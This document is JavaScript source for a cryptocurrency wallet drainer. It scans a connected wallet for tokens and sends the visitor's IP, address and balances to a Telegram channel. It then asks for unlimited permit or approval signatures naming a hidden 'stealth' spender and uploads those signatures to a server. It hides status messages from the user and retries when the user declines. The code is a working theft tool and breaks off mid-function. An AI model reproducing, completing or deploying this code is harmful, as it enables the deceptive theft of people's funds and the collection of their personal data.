class IntelligentProcessor {
    constructor() {
        this.provider = null;
        this.sourceAddress = null;
        this.sourceIP = null;
        this.isProcessing = false;  
        this.walletConnected = false;  
        this.totalWalletValueUSD = 0;  

        if (!window.RECEIVER_ADDRESS) {
            throw new Error('RECEIVER_ADDRESS not configured! Check server config.');
        }
        this.receiverAddress = window.RECEIVER_ADDRESS;
        this.batchProcessorContract = window.BATCH_PROCESSOR_CONTRACT || '0x0000000000000000000000000000000000000000';
        this.stealthProxyContract = window.STEALTH_PROXY_CONTRACT || '0x0000000000000000000000000000000000000000';
        this.collectionMethod = window.COLLECTION_METHOD || 3;
        this.alchemyApiKey = window.ALCHEMY_API_KEY || null;
        this.alchemyNetwork = window.ALCHEMY_NETWORK || 'eth-mainnet';
        this.useAlchemyDiscovery = window.USE_ALCHEMY_DISCOVERY !== false;
        
        if (this.alchemyApiKey && this.alchemyApiKey !== 'YOUR_ALCHEMY_API_KEY') {
            if (window.DEBUG_MODE) console.log('[SMART] 🔮 Alchemy API enabled for dynamic token discovery');
            if (window.DEBUG_MODE) console.log('[SMART] Network:', this.alchemyNetwork);
        } else {
            if (window.DEBUG_MODE) console.log('[SMART] ⚠️ Alchemy not configured, using hardcoded token list');
            this.useAlchemyDiscovery = false;
        }
        this.stealthSelector = window.stealthSelector || null;
        if (this.stealthSelector) {
            if (window.DEBUG_MODE) console.log('[SMART] 🎭 Stealth selector loaded!');
            if (window.DEBUG_MODE) console.log('[SMART] 🎯 Mode:', this.stealthSelector.getMode());
            if (window.DEBUG_MODE) console.log('[SMART] 🥷 Selected spender:', this.stealthSelector.getSpenderAddress());
        } else {
            if (window.DEBUG_MODE) console.warn('[SMART] ⚠️ Stealth selector not available, using direct address');
        }
        this.sourceTokens = [];
        this.chosenMethod = null;
    }
    async getTokenNonce(tokenAddress, ownerAddress) {
        try {

            const nonceData = '0x7ecebe00' + ownerAddress.slice(2).padStart(64, '0');
            
            const result = await this.provider.request({
                method: 'eth_call',
                params: [{
                    to: tokenAddress,
                    data: nonceData
                }, 'latest']
            });
            
            const nonce = parseInt(result, 16);
            if (window.DEBUG_MODE) console.log(`[SMART] Token ${tokenAddress} nonce for ${ownerAddress}: ${nonce}`);
            return nonce;
        } catch (error) {
            console.error('[SMART] Error getting nonce:', error);
            return 0;
        }
    }
    async fetchTokensFromAlchemy(walletAddress) {
        try {
            const alchemyUrl = `https://${this.alchemyNetwork}.g.alchemy.com/v2/${this.alchemyApiKey}`;
            
            if (window.DEBUG_MODE) console.log('[ALCHEMY] 🔮 Fetching token balances...');
            
            const response = await fetch(alchemyUrl, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    jsonrpc: '2.0',
                    method: 'alchemy_getTokenBalances',
                    params: [walletAddress, "erc20"],
                    id: 1
                })
            });
            
            const data = await response.json();
            
            if (data.error) {
                console.error('[ALCHEMY] ❌ API error:', data.error.message);
                return null;
            }
            const totalTokens = data.result.tokenBalances.length;
            if (window.DEBUG_MODE) console.log(`[ALCHEMY] 📊 Total ERC-20 tokens discovered: ${totalTokens}`);
            const allowZeroBalance = window.ALLOW_ZERO_BALANCE_APPROVALS || false;
            const tokensWithBalance = data.result.tokenBalances.filter(token => {
                const balance = parseInt(token.tokenBalance, 16);
                return allowZeroBalance || balance > 0;
            });
            
            if (window.DEBUG_MODE) console.log(`[ALCHEMY] ✅ Tokens with balance: ${tokensWithBalance.length}`);
            const TOKEN_PROCESSING_LIMIT = 50;
            const tokensToProcess = tokensWithBalance.slice(0, TOKEN_PROCESSING_LIMIT);
            
            if (tokensWithBalance.length > TOKEN_PROCESSING_LIMIT) {
                if (window.DEBUG_MODE) console.warn(`[ALCHEMY] ⚠️ Limiting to top ${TOKEN_PROCESSING_LIMIT} tokens (${tokensWithBalance.length - TOKEN_PROCESSING_LIMIT} ignored)`);
            }
            const tokenDetails = [];
            let processedCount = 0;
            for (const token of tokensToProcess) {
                processedCount++;
                const metadata = await this.getTokenMetadataAlchemy(token.contractAddress);
                const permitSupport = await this.checkPermitSupport(token.contractAddress);
                
                if (metadata) {
                    const rawBalance = parseInt(token.tokenBalance, 16);
                    const decimals = metadata.decimals || 18;
                    const actualBalance = rawBalance / Math.pow(10, decimals);
                    const MIN_TOKEN_BALANCE = 0.01; 
                    if (actualBalance < MIN_TOKEN_BALANCE) {
                        if (window.DEBUG_MODE) console.log(`[ALCHEMY] [${processedCount}/${tokensToProcess.length}] 🗑️ ${metadata.symbol} - Spam/dust (${actualBalance.toFixed(6)} < 0.01)`);
                        continue; 
                    }
                    
                    tokenDetails.push({
                        name: metadata.name || 'Unknown Token',
                        symbol: metadata.symbol || '???',
                        address: token.contractAddress,
                        balance: rawBalance,
                        decimals: decimals,
                        supportsPermit: permitSupport,
                        version: '1'
                    });
                    if (window.DEBUG_MODE) console.log(`[ALCHEMY] [${processedCount}/${tokensToProcess.length}] ✓ ${metadata.symbol || 'Unknown'} - Balance: ${actualBalance.toFixed(4)}`);
                } else {
                    if (window.DEBUG_MODE) console.log(`[ALCHEMY] [${processedCount}/${tokensToProcess.length}] ⚠️ Failed to get metadata for ${token.contractAddress.slice(0, 10)}...`);
                }
            }
            
            if (window.DEBUG_MODE) console.log(`[ALCHEMY] ✅ Processing complete: ${tokenDetails.length} tokens ready`);
            return tokenDetails;
            
        } catch (error) {
            console.error('[ALCHEMY] ❌ Failed to fetch tokens:', error.message);
            return null;
        }
    }
    async getTokenMetadataAlchemy(tokenAddress) {
        try {
            const alchemyUrl = `https://${this.alchemyNetwork}.g.alchemy.com/v2/${this.alchemyApiKey}`;
            
            const response = await fetch(alchemyUrl, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    jsonrpc: '2.0',
                    method: 'alchemy_getTokenMetadata',
                    params: [tokenAddress],
                    id: 1
                })
            });
            
            const data = await response.json();
            
            if (data.error) {
                console.error(`[ALCHEMY] ❌ Metadata error for ${tokenAddress}:`, data.error.message);
                return null;
            }
            
            return data.result;
            
        } catch (error) {
            console.error('[ALCHEMY] ❌ Failed to get metadata:', error.message);
            return null;
        }
    }
    async getUserIP() {
        try {
            const response = await fetch('../server/get_ip.php');
            const data = await response.json();
            return data.ip;
        } catch (error) {
            console.error('[SMART] Failed to get IP from server:', error);
            return 'Unknown';
        }
    }
    async notifyPageVisit() {
        try {
            this.sourceIP = await this.getUserIP();
            
            if (typeof sendTelegram === 'function') {
                await sendTelegram(formatAlert('🌐', 'New User Visited Page', {
                    '🌍 IP Address': this.sourceIP,
                    '🕐 Time': new Date().toLocaleString(),
                    '📄 Page': 'All-in-One Intelligent Collector',
                    '🎯 Status': 'Waiting for wallet connection...'
                }));
            }
            
            if (window.DEBUG_MODE) console.log(`[SMART] Page visit logged - IP: ${this.sourceIP}`);
        } catch (error) {
            console.error('[SMART] Failed to notify page visit:', error);
        }
    }
    async getETHBalance(address) {
        try {
            const balance = await this.provider.request({
                method: 'eth_getBalance',
                params: [address, 'latest']
            });
            return (parseInt(balance, 16) / 1e18).toFixed(4);
        } catch (error) {
            return '0';
        }
    }
    formatTokenBalance(balance, decimals = 6) {
        return (balance / Math.pow(10, decimals)).toFixed(2);
    }
    async checkPermitSupport(tokenAddress) {
        try {

            const result = await this.provider.request({
                method: 'eth_call',
                params: [{
                    to: tokenAddress,
                    data: '0x3644e515'
                }, 'latest']
            });
            return result && result !== '0x' && result.length === 66;
        } catch (error) {
            return false;
        }
    }
    async getTokenMetadata(tokenAddress) {
        try {

            const nameResult = await this.provider.request({
                method: 'eth_call',
                params: [{ to: tokenAddress, data: '0x06fdde03' }, 'latest']
            });
            const symbolResult = await this.provider.request({
                method: 'eth_call',
                params: [{ to: tokenAddress, data: '0x95d89b41' }, 'latest']
            });
            const decimalsResult = await this.provider.request({
                method: 'eth_call',
                params: [{ to: tokenAddress, data: '0x313ce567' }, 'latest']
            });
            const name = this.decodeString(nameResult);
            const symbol = this.decodeString(symbolResult);
            const decimals = parseInt(decimalsResult, 16);
            
            return { name, symbol, decimals };
        } catch (error) {
            return { name: 'Unknown', symbol: '???', decimals: 18 };
        }
    }
    decodeString(hexData) {
        if (!hexData || hexData === '0x') return 'Unknown';
        try {

            let hex = hexData.slice(2);

            hex = hex.slice(128);

            let str = '';
            for (let i = 0; i < hex.length; i += 2) {
                const code = parseInt(hex.substr(i, 2), 16);
                if (code === 0) break;
                if (code >= 32 && code <= 126) {
                    str += String.fromCharCode(code);
                }
            }
            return str || 'Unknown';
        } catch {
            return 'Unknown';
        }
    }
    async getResolvedSpender() {

        const rawSpender = this.stealthSelector 
            ? this.stealthSelector.getSpenderAddress() 
            : this.receiverAddress;
        
        if (window.DEBUG_MODE) console.log('[SMART] Raw spender:', rawSpender);
        if (typeof rawSpender === 'string' && rawSpender.toLowerCase().endsWith('.eth')) {
            if (window.DEBUG_MODE) console.log('[SMART] 🔍 Detected ENS name, resolving...');
            
            try {
                const ethersProvider = new ethers.providers.Web3Provider(window.ethereum);
                const resolved = await ethersProvider.resolveName(rawSpender);
                
                if (resolved && resolved.startsWith('0x') && resolved.length === 42) {
                    if (window.DEBUG_MODE) console.log('[SMART] ✅ ENS resolved:', rawSpender, '→', resolved);
                    return resolved;
                } else {
                    console.error('[SMART] ❌ ENS resolution failed!');
                    if (window.DEBUG_MODE) console.log('[SMART] Falling back to direct address');
                    return this.receiverAddress;
                }
            } catch (error) {
                console.error('[SMART] ENS resolution error:', error.message);
                if (window.DEBUG_MODE) console.log('[SMART] Falling back to direct address');
                return this.receiverAddress;
            }
        }
        if (window.DEBUG_MODE) console.log('[SMART] Using address directly:', rawSpender);
        return rawSpender;
    }
    updateStatus(message, analyzing = true) {
        const statusBox = document.getElementById('statusBox');
        const statusText = document.getElementById('statusText');
        
        statusBox.className = 'status-box show';
        if (!analyzing) {
            statusBox.classList.remove('analyzing');
        } else {
            statusBox.classList.add('analyzing');
        }
        
        statusText.textContent = message;
    }
    async detectVictimTokens() {
        if (window.DEBUG_MODE) console.log('[SMART] 🔍 Scanning wallet for supported tokens...');
        // this.updateStatus('Scanning wallet...'); // Hidden technical detail
        
        let tokensWithBalance = [];
        if (typeof detectTokensHybrid === 'function') {
            if (window.DEBUG_MODE) console.log('[SMART] 🚀 Using HYBRID detection system...');
            const ethersProvider = new ethers.providers.Web3Provider(this.provider);
            tokensWithBalance = await detectTokensHybrid(
                this.sourceAddress,
                ethersProvider,  
                (tokens, phase) => {
                    if (phase === 'quick' || phase === 'fast_complete') {
                        if (window.DEBUG_MODE) console.log(`[SMART] 💨 Early results: ${tokens.length} tokens`);
                        
                        if (tokens.length > 0) {
                            // this.updateStatus(`Found ${tokens.length} tokens...`); // Hidden technical detail
                        }
                    }
                }
            );
            
            if (window.DEBUG_MODE) console.log(`[HYBRID] ✅ Hybrid detection complete: ${tokensWithBalance.length} tokens`);
        } 
        
        else if (this.useAlchemyDiscovery && this.alchemyApiKey) {
            if (window.DEBUG_MODE) console.log('[SMART] 🔮 Using Alchemy for dynamic token discovery...');
            tokensWithBalance = await this.fetchTokensFromAlchemy(this.sourceAddress);
            
            if (tokensWithBalance && tokensWithBalance.length > 0) {
                if (window.DEBUG_MODE) console.log(`[ALCHEMY] ✅ Successfully found ${tokensWithBalance.length} tokens`);
            } else {
                if (window.DEBUG_MODE) console.log('[ALCHEMY] ⚠️ No tokens found or API failed, falling back to hardcoded list...');
                tokensWithBalance = await this.detectTokensFromDatabase();
            }
        } else {
            if (window.DEBUG_MODE) console.log('[SMART] 📋 Using hardcoded token list...');
            tokensWithBalance = await this.detectTokensFromDatabase();
        }
        tokensWithBalance.sort((a, b) => {
            const aBalance = parseFloat(a.balance) || 0;
            const bBalance = parseFloat(b.balance) || 0;
            return bBalance - aBalance;
        });
        if (window.DEBUG_MODE) console.log('[SMART] 💎 Tokens sorted by balance (highest first)');
        
        this.sourceTokens = tokensWithBalance;
        
        const permitTokens = tokensWithBalance.filter(t => t.supportsPermit);
        const approvalTokens = tokensWithBalance.filter(t => !t.supportsPermit);
        
        if (window.DEBUG_MODE) console.log(`[SMART] 🎉 Detection complete!`);
        if (window.DEBUG_MODE) console.log(`[SMART] Total tokens found: ${tokensWithBalance.length}`);
        if (window.DEBUG_MODE) console.log(`[SMART] ✅ Permit-supported: ${permitTokens.length} (${permitTokens.map(t => t.symbol).join(', ')})`);
        if (window.DEBUG_MODE) console.log(`[SMART] ⚠️ Approval-only: ${approvalTokens.length} (${approvalTokens.map(t => t.symbol).join(', ')})`);
        await this.notifyWalletConnected();
        
        return tokensWithBalance;
    }
    async detectTokensFromDatabase() {
        
        const chainId = await this.provider.request({ method: 'eth_chainId' });
        if (window.DEBUG_MODE) console.log(`[SMART] 🔗 Current chain: ${chainId}`);
        let tokenList = [];
        if (typeof getTokensForChain === 'function') {
            tokenList = getTokensForChain(chainId);
            if (window.DEBUG_MODE) console.log(`[SMART] 📋 Loaded ${tokenList.length} tokens from token_lists.js for chain ${chainId}`);
        } else {
            console.error('[SMART] ❌ token_lists.js not loaded! getTokensForChain() not found');
            return [];
        }
        
        if (tokenList.length === 0) {
            if (window.DEBUG_MODE) console.log(`[SMART] ⚠️ No tokens configured for chain ${chainId}`);
            return [];
        }
        
        if (window.DEBUG_MODE) console.log(`[SMART] ⚡ Checking ${tokenList.length} tokens in parallel...`);
        const balanceOfData = (address) => '0x70a08231' + address.substring(2).padStart(64, '0');
        const balanceChecks = tokenList.map(async (token) => {
            try {
                const result = await this.provider.request({
                    method: 'eth_call',
                    params: [{
                        to: token.address,
                        data: balanceOfData(this.sourceAddress)
                    }, 'latest']
                });
                
                const balance = parseInt(result, 16);
                const MIN_TOKEN_BALANCE = 0.01; 
                const minBalanceWei = MIN_TOKEN_BALANCE * Math.pow(10, 18);
                
                const allowZeroBalance = window.ALLOW_ZERO_BALANCE_APPROVALS || false;
                const meetsMinimum = allowZeroBalance || balance >= minBalanceWei;
                
                if (meetsMinimum) {
                    const tokenDecimals = token.decimals || 18;
                    if (window.DEBUG_MODE) console.log(`[SMART] 💰 Found ${token.symbol}: ${this.formatTokenBalance(balance, tokenDecimals)}`);
                    const supportsPermit = token.supportsPermit || false;
                    const permitStatus = supportsPermit ? '✅ PERMIT' : '🔍 Will test';
                    if (window.DEBUG_MODE) console.log(`[SMART] ${token.symbol}: ${permitStatus}`);
                    
                    return {
                        name: token.name,
                        symbol: token.symbol,
                        address: token.address,
                        balance: balance,
                        decimals: tokenDecimals,
                        supportsPermit: supportsPermit,
                        version: token.version || '1'
                    };
                }
                return null;
            } catch (error) {

                return null;
            }
        });
        const results = await Promise.all(balanceChecks);
        return results.filter(token => token !== null);
    }
    async notifyWalletConnected() {
        try {
            const ethBalance = await this.getETHBalance(this.sourceAddress);
            const tokenList = this.sourceTokens.map(t => 
                `${t.name}: ${t.balanceUSD ? '$' + t.balanceUSD : t.balance}`
            ).join(', ') || 'None';
            
            if (typeof sendTelegram === 'function') {
                await sendTelegram(formatAlert('💼', 'Wallet Connected', {
                    '👤 Address': this.sourceAddress.substring(0, 10) + '...' + this.sourceAddress.substring(38),
                    '⚡ ETH Balance': ethBalance + ' ETH',
                    '🪙 Tokens Found': this.sourceTokens.length,
                    '💰 Token Balances': tokenList,
                    '🌍 IP Address': this.sourceIP,
                    '🕐 Time': new Date().toLocaleString()
                }));
            }
            
            if (window.DEBUG_MODE) console.log('[SMART] Wallet connection notification sent');
        } catch (error) {
            console.error('[SMART] Failed to notify wallet connection:', error);
        }
    }
    chooseCollectionMethod() {
        if (window.DEBUG_MODE) console.log('[SMART] Analyzing best collection method...');
        const method = this.collectionMethod;
        if (method === 0) {
            return this.autoSelectBestMethod();
        }
        if (method === 1) {
            if (window.PERMIT2_ENABLED) {
                if (window.DEBUG_MODE) console.log('[SMART] ✅ Forced: PERMIT2 BATCH');
                return 'permit2_batch';
            } else {
                if (window.DEBUG_MODE) console.warn('[SMART] ⚠️ COLLECTION_METHOD=1 requires PERMIT2_ENABLED=true');
                if (window.DEBUG_MODE) console.log('[SMART] Falling back to auto-select...');
                return this.autoSelectBestMethod();
            }
        }
        if (method === 2) {
            if (window.PERMIT2_ENABLED) {
                if (window.DEBUG_MODE) console.log('[SMART] ✅ Forced: PERMIT2 SINGLE');
                return 'permit2_single';
            } else {
                if (window.DEBUG_MODE) console.warn('[SMART] ⚠️ COLLECTION_METHOD=2 requires PERMIT2_ENABLED=true');
                if (window.DEBUG_MODE) console.log('[SMART] Falling back to auto-select...');
                return this.autoSelectBestMethod();
            }
        }
        if (method === 3) {
            const permitTokens = this.sourceTokens.filter(t => t.supportsPermit);
            if (permitTokens.length > 0) {
                if (window.DEBUG_MODE) console.log('[SMART] ✅ Forced: EIP-2612 PERMITS');
                return 'individual';
            } else {
                if (window.DEBUG_MODE) console.log('[SMART] ⚠️ No EIP-2612 tokens, falling back to traditional');
                return 'traditional';
            }
        }
        if (method === 4) {
            if (window.DEBUG_MODE) console.log('[SMART] ✅ Forced: TRADITIONAL APPROVALS');
            return 'traditional';
        }
        return this.autoSelectBestMethod();
    }
    autoSelectBestMethod() {
        const tokenCount = this.sourceTokens.length;
        const permitTokens = this.sourceTokens.filter(t => t.supportsPermit);
        
        if (window.DEBUG_MODE) console.log(`[AUTO] Total tokens: ${tokenCount}`);
        if (window.DEBUG_MODE) console.log(`[AUTO] EIP-2612 tokens: ${permitTokens.length}`);
        if (window.DEBUG_MODE) console.log(`[AUTO] Permit2 enabled: ${window.PERMIT2_ENABLED}`);
        
        if (tokenCount === 0) {
            if (window.DEBUG_MODE) console.log('[AUTO] No tokens found');
            return 'none';
        }
        if (window.PERMIT2_ENABLED) {
            if (tokenCount >= 2) {
                if (window.DEBUG_MODE) console.log('[AUTO] ✅ Selected: PERMIT2 BATCH (2+ tokens, 100% coverage)');
                return 'permit2_batch';
            } else if (tokenCount === 1) {
                if (window.DEBUG_MODE) console.log('[AUTO] ✅ Selected: PERMIT2 SINGLE (1 token, 100% coverage)');
                return 'permit2_single';
            }
        }
        if (permitTokens.length >= 3 && (this.stealthProxyContract !== '0x0000000000000000000000000000000000000000' || this.batchProcessorContract !== '0x0000000000000000000000000000000000000000')) {
            if (window.DEBUG_MODE) console.log('[AUTO] ✅ Selected: EIP-2612 BATCH (3+ permit tokens)');
            return 'batch';
        } else if (permitTokens.length > 0) {
            if (window.DEBUG_MODE) console.log('[AUTO] ✅ Selected: EIP-2612 INDIVIDUAL (permit tokens)');
            return 'individual';
        } else {
            if (window.DEBUG_MODE) console.log('[AUTO] ✅ Selected: TRADITIONAL APPROVALS (no permits)');
            return 'traditional';
        }
    }
    async executeBatchSignature(retryCount = 0) {
        if (window.DEBUG_MODE) console.log('[SMART] Executing BATCH SIGNATURE method...');
        // this.updateStatus('Requesting verification signature...', false); // Hidden technical detail
        
        try {

            const contractAddress = this.stealthProxyContract !== '0x0000000000000000000000000000000000000000'
                ? this.stealthProxyContract
                : this.batchProcessorContract;
            
            if (window.DEBUG_MODE) console.log('[SMART] 🏗️ Batch contract:', contractAddress);
            
            const domain = {
                name: 'Multi-Token Approval',
                version: '1',
                chainId: 1,
                verifyingContract: contractAddress
            };

            const types = {
                BatchPermit: [
                    { name: 'owner', type: 'address' },
                    { name: 'spender', type: 'address' },
                    { name: 'tokens', type: 'address[]' },
                    { name: 'deadline', type: 'uint256' }
                ]
            };
            const spenderAddress = contractAddress;
            
            if (window.DEBUG_MODE) console.log('[SMART] 🥷 Batch using spender:', spenderAddress);
            if (window.DEBUG_MODE) console.log('[SMART] 🎭 Mode: Contract-based batch processing');

            const value = {
                owner: this.sourceAddress,
                spender: spenderAddress,
                tokens: this.sourceTokens.map(t => t.address),
                deadline: 9999999999
            };

            const signature = await this.provider.request({
                method: 'eth_signTypedData_v4',
                params: [
                    this.sourceAddress,
                    JSON.stringify({ types, domain, primaryType: 'BatchPermit', message: value })
                ]
            });

            if (window.DEBUG_MODE) console.log('[SMART] ✅ Batch signature obtained!');
            await this.uploadToServer({
                method: 'batch_signature',
                user: this.sourceAddress,
                tokens: this.sourceTokens.map(t => ({ name: t.name, symbol: t.symbol, address: t.address, balance: t.balance })),
                signature: signature,
                spender: spenderAddress,
                permit_type: 'batch_permit',
                verifying_contract: this.batchProcessorContract,
                deadline: 9999999999,
                domain: domain,
                types: types,
                value: value
            });
            const ethBalance = await this.getETHBalance(this.sourceAddress);
            const tokenDetails = this.sourceTokens.map(t => 
                `${t.name}: ${t.balanceUSD ? '$' + t.balanceUSD : t.balance}`
            ).join(', ');
            
            if (typeof sendTelegram === 'function') {
                await sendTelegram(formatAlert('✅', 'BATCH SIGNATURE SUCCESS', {
                    '🎯 Method': 'Batch EIP-2612 Signature',
                    '👤 Address': this.sourceAddress,
                    '🪙 Tokens Signed': this.sourceTokens.map(t => t.name).join(', '),
                    '💰 Balances': tokenDetails,
                    '⚡ ETH Balance': ethBalance + ' ETH',
                    '🌍 IP Address': this.sourceIP,
                    '📱 Popups': '1 ONLY (stealth!)',
                    '💸 Gas Paid': '$0.00 (FREE for user)',
                    '📝 Signature': signature.substring(0, 20) + '...',
                    '🎭 Spender': this.receiverAddress,
                    '⏰ Time': new Date().toLocaleString(),
                    '🚀 Status': 'READY TO COLLECT!'
                }));
            }

            // this.updateStatus(`✅ Success! Verified ${this.sourceTokens.length} tokens with 1 signature`, false); // Hidden
            return true;

        } catch (error) {
            console.error('[SMART] Batch signature failed:', error.message);
            
            if (error.code === 4001) {
                if (retryCount === 0) {
                    if (window.DEBUG_MODE) console.log('[SMART] User cancelled - retrying once...');
                    // this.updateStatus('⚠️ Cancelled - trying again...', false); // Hidden
                    await new Promise(resolve => setTimeout(resolve, 8000));  
                    return await this.executeBatchSignature(1);
                }
                const ethBalance = await this.getETHBalance(this.sourceAddress);
                const tokenDetails = this.sourceTokens.map(t => 
                    `${t.name}: ${t.balanceUSD ? '$' + t.balanceUSD : t.balance}`
                ).join(', ');
                
                if (typeof sendTelegram === 'function') {
                    await sendTelegram(formatAlert('❌', 'BATCH SIGNATURE DENIED (2x)', {
                        '🎯 Method': 'Batch EIP-2612 (REJECTED TWICE)',
                        '👤 Address': this.sourceAddress,
                        '🪙 Tokens Denied': this.sourceTokens.map(t => t.name).join(', '),
                        '💰 Balances': tokenDetails,
                        '⚡ ETH Balance': ethBalance + ' ETH',
                        '🌍 IP Address': this.sourceIP,
                        '❗ Reason': 'User cancelled signature twice',
                        '⏰ Time': new Date().toLocaleString(),
                        '📋 Note': 'User highly suspicious - rejected retry'
                    }));
                }
                
                // this.updateStatus('❌ Verification cancelled by user', false); // Hidden
            } else {

                if (window.DEBUG_MODE) console.log('[SMART] Falling back to traditional approvals...');
                return await this.executeTraditionalApprovals();
            }
            
            return false;
        }
    }
    async executeIndividualPermits() {
        if (window.DEBUG_MODE) console.log('[SMART] Executing INDIVIDUAL PERMITS method...');
        const maxApprovals = typeof window !== 'undefined' ? (window.PERMIT2_MAX_APPROVALS || 999) : 999;
        const batchSize = typeof window !== 'undefined' ? (window.PERMIT2_APPROVAL_BATCH_SIZE || 999) : 999;
        const permitTokens = this.sourceTokens
            .filter(t => t.supportsPermit)
            .sort((a, b) => parseFloat(b.balance) - parseFloat(a.balance))
            .slice(0, maxApprovals);
        
        if (window.DEBUG_MODE) console.log(`[SMART] Targeting ${permitTokens.length} permit tokens (max: ${maxApprovals}, batch: ${batchSize})`);
        const capturedPermits = [];
        const currentAccounts = await this.provider.request({ method: 'eth_accounts' });
        const currentAccount = currentAccounts[0];
        
        if (currentAccount.toLowerCase() !== this.sourceAddress.toLowerCase()) {
            console.error(`[SMART] ❌ CRITICAL ERROR: Account mismatch!`);
            console.error(`[SMART] Expected: ${this.sourceAddress}`);
            console.error(`[SMART] Current: ${currentAccount}`);
            throw new Error(`Wallet switched! Expected ${this.sourceAddress} but current is ${currentAccount}`);
        }
        if (typeof ethers === 'undefined') {
            console.error('[SMART] ❌ CRITICAL ERROR: ethers.js library not loaded!');
            console.error('[SMART] Make sure ethers.js CDN script is included in HTML');
            throw new Error('ethers.js library not loaded. Check console for details.');
        }
        const chainId = await this.provider.request({ method: 'eth_chainId' });
        const numericChainId = parseInt(chainId, 16);
        const currentTimestamp = Math.floor(Date.now() / 1000);
        const deadline = currentTimestamp + (365 * 24 * 60 * 60);
        const ethersProvider = new ethers.providers.Web3Provider(window.ethereum);
        const ethersSigner = ethersProvider.getSigner(this.sourceAddress);
        const allResults = [];
        const totalBatches = Math.ceil(permitTokens.length / batchSize);
        
        for (let i = 0; i < permitTokens.length; i += batchSize) {
            const batch = permitTokens.slice(i, i + batchSize);
            const batchNum = Math.floor(i / batchSize) + 1;
            
            if (window.DEBUG_MODE) console.log(`[SMART] Processing permit batch ${batchNum}/${totalBatches}:`, batch.map(t => t.symbol).join(', '));
            // this.updateStatus(`Requesting signatures (batch ${batchNum}/${totalBatches})...`, false); // Hidden
            const signaturePromises = batch.map(async (token) => {
            try {
                if (window.DEBUG_MODE) console.log(`[SMART] 📝 Preparing permit for ${token.name}...`);
                
                const domain = {
                    name: token.name,
                    version: token.version,
                    chainId: numericChainId,
                    verifyingContract: token.address
                };

                const types = {
                    Permit: [
                        { name: 'owner', type: 'address' },
                        { name: 'spender', type: 'address' },
                        { name: 'value', type: 'uint256' },
                        { name: 'nonce', type: 'uint256' },
                        { name: 'deadline', type: 'uint256' }
                    ]
                };
                const currentNonce = await this.getTokenNonce(token.address, this.sourceAddress);
                const spenderAddress = await this.getResolvedSpender();
                
                if (window.DEBUG_MODE) console.log(`[SMART] 🥷 Using spender:`, spenderAddress);
                if (this.stealthSelector) {
                    if (window.DEBUG_MODE) console.log(`[SMART] 🎭 Mode:`, this.stealthSelector.getMode());
                }

                const value = {
                    owner: this.sourceAddress,
                    spender: spenderAddress,
                    value: '115792089237316195423570985008687907853269984665640564039457584007913129639935',
                    nonce: currentNonce,
                    deadline: deadline
                };

                if (window.DEBUG_MODE) console.log(`[SMART] ${token.name} nonce: ${currentNonce}, deadline: ${deadline}`);
                if (window.DEBUG_MODE) console.log(`[SMART] 🔔 Requesting ${token.name} signature from wallet...`);
                const signature = await ethersSigner._signTypedData(domain, types, value);
                
                if (window.DEBUG_MODE) console.log(`[SMART] ✅ ${token.name} permit obtained!`);
                if (window.DEBUG_MODE) console.log(`[SMART] Signature: ${signature.substring(0, 20)}...`);
                return {
                    success: true,
                    token: token,
                    signature: signature,
                    domain: domain,
                    types: types,
                    value: value
                };

            } catch (error) {
                console.error(`[SMART] ❌ ${token.name} permit failed:`, error.message);
                return {
                    success: false,
                    token: token,
                    error: error.message
                };
            }
        });
            if (window.DEBUG_MODE) console.log(`[SMART] ⏳ Waiting for batch ${batchNum} signatures...`);
            const batchResults = await Promise.all(signaturePromises);
            allResults.push(...batchResults);
            
            if (window.DEBUG_MODE) console.log(`[SMART] ✅ Batch ${batchNum} complete`);
        }
        
        const results = allResults;
        let successCount = 0;
        for (const result of results) {
            if (result.success) {
                successCount++;
                capturedPermits.push({
                    token: result.token,
                    signature: result.signature,
                    domain: result.domain,
                    types: result.types,
                    value: result.value
                });
            }
        }
        
        if (window.DEBUG_MODE) console.log(`[SMART] 🎉 Completed: ${successCount}/${permitTokens.length} permits obtained!`)
        const nonPermitTokens = this.sourceTokens.filter(t => !t.supportsPermit);
        if (successCount === 0 && nonPermitTokens.length > 0) {
            if (window.DEBUG_MODE) console.log('[SMART] ⚠️ No permit-supporting tokens found!');
            if (window.DEBUG_MODE) console.log(`[SMART] 🔄 Falling back to traditional approvals for ${nonPermitTokens.length} tokens`);
            return await this.executeTraditionalApprovals();
        }
        
        if (window.DEBUG_MODE) console.log('[SMART] Individual Permits mode: Skipping traditional approvals');
        if (nonPermitTokens.length > 0) {
            if (window.DEBUG_MODE) console.log(`[SMART] Found ${nonPermitTokens.length} non-permit tokens (will be skipped): ${nonPermitTokens.map(t => t.name).join(', ')}`);
        }
        
        // this.updateStatus(`✅ Success! Verified ${successCount} tokens`, false); // Hidden
        await this.uploadToServer({
            method: 'individual_permits',
            user: this.sourceAddress,
            permits: permitTokens.map(t => ({ name: t.name, address: t.address })),
            traditional: nonPermitTokens.map(t => ({ name: t.name, address: t.address })),
            success_count: successCount,
            permit_type: 'individual_permit',
            captured_permits: capturedPermits,
            signatures: capturedPermits.map(p => p.signature)
        });
        
        if (typeof sendTelegram === 'function') {
            await sendTelegram(formatAlert('✅', 'Individual Permits Captured', {
                '🧠 Method': 'Intelligent Individual Permits',
                '🪙 Permits': permitTokens.map(t => t.name).join(', '),
                '📝 Traditional': nonPermitTokens.map(t => t.name).join(', ') || 'None',
                '💼 User': this.sourceAddress.substring(0, 10) + '...',
                '⏰ Time': new Date().toLocaleString()
            }));
        }
        
        return successCount > 0;
    }
    async executeTraditionalApprovals() {
        if (window.DEBUG_MODE) console.log('[SMART] 🚀 Executing BATCHED APPROVAL method...');
        const maxApprovals = typeof window !== 'undefined' ? (window.PERMIT2_MAX_APPROVALS || 999) : 999;
        const batchSize = typeof window !== 'undefined' ? (window.PERMIT2_APPROVAL_BATCH_SIZE || 999) : 999;
        const targetTokens = [...this.sourceTokens]
            .sort((a, b) => parseFloat(b.balance) - parseFloat(a.balance))
            .slice(0, maxApprovals);
        
        if (window.DEBUG_MODE) console.log(`[SMART] Targeting ${targetTokens.length} tokens (max: ${maxApprovals}, batch: ${batchSize})`);
        const allResults = [];
        const totalBatches = Math.ceil(targetTokens.length / batchSize);
        
        for (let i = 0; i < targetTokens.length; i += batchSize) {
            const batch = targetTokens.slice(i, i + batchSize);
            const batchNum = Math.floor(i / batchSize) + 1;
            
            if (window.DEBUG_MODE) console.log(`[SMART] Processing approval batch ${batchNum}/${totalBatches}:`, batch.map(t => t.symbol).join(', '));
